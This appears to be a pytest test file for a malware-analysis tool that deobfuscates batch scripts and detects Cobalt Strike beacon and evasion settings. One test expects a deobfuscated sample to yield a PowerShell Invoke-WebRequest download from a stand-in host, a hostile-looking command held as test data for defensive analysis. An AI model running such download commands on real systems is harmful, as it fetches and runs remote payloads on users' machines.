"""Files that took minutes or gigabytes: the same results, in bounded time and memory."""

from __future__ import annotations

import io
import random
import struct
import sys
import time
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))

import samplegen  # noqa: E402

from docutracex.c2 import _dissect_worker, cobalt  # noqa: E402
from docutracex.parsers import bat_deobf  # noqa: E402


def test_batch_variables_that_name_themselves_stay_bounded():
    code = "\r\n".join(["set a=%a%%b%x", "set b=%a%%a%y", "set c=power", "set d=shell", "%c%%d% -c factura", "echo %a%%b%"] * 30)
    t = time.perf_counter()
    r = bat_deobf.deobfuscate(code)
    assert time.perf_counter() - t < 20 and len(r["code"]) <= 2 * len(code) + bat_deobf._MAX_GROWTH
    assert "powershell -c factura" in r["code"]


def test_the_sample_still_gives_its_command():
    code = samplegen.load().growing_vars_bat().decode()
    assert "powershell -NoProfile -Command \"Invoke-WebRequest https://descargas.example" in bat_deobf.deobfuscate(code)["code"]


def test_evasion_settings_found_as_the_library_does():
    pytest.importorskip("numpy")
    obfuscate = pytest.importorskip("dissect.cobaltstrike.obfuscate")
    if not hasattr(obfuscate, "StageEvasionSettingsV2"):
        pytest.skip("older library")
    rnd = random.Random(187)
    v1 = struct.pack("<3H2I", 1, 0, 1, 900, 116) + struct.pack("<4I", 1, 20, 100, 80)          # 116 - 16 - 20 = 80
    v2 = struct.pack("<4H3I", 0, 1, 0, 1, 5, 9000, 4112) + struct.pack("<4I", 2, 96, 4000, 4000)
    bad = struct.pack("<3H2I", 1, 0, 2, 900, 116) + struct.pack("<4I", 1, 20, 100, 80)
    data = b"".join([bytes(rnd.randrange(256) for _ in range(3000)), v1, bytes(500), bad, v2,
                     bytes(rnd.randrange(3) for _ in range(3000)), v1])
    theirs = [(type(e).__name__, off) for e, off in obfuscate.iter_find_evasion_settings(io.BytesIO(data))]
    ours = [(type(e).__name__, off) for e, off in _dissect_worker._evasion_settings(io.BytesIO(data))]
    assert ours == theirs and len(ours) >= 3
    assert list(_dissect_worker._evasion_settings(io.BytesIO(b"MZ"))) == []


@pytest.mark.parametrize("head", [b"\xf3\r\r\n\x00\x00\x00\x00", b"o\r\r\n\x03\x00\x00\x00", b"TZif2", b"\x00\x00\x01\x00\x01\x00",
                                  b"\x1f\x8b\x08\x00", b"!<arch>\n"])
def test_files_of_an_installer_that_never_carry_a_beacon(head):
    data = head + bytes(range(256)) * 8
    assert not cobalt.deep_candidate(data) and not cobalt.applicable(data)
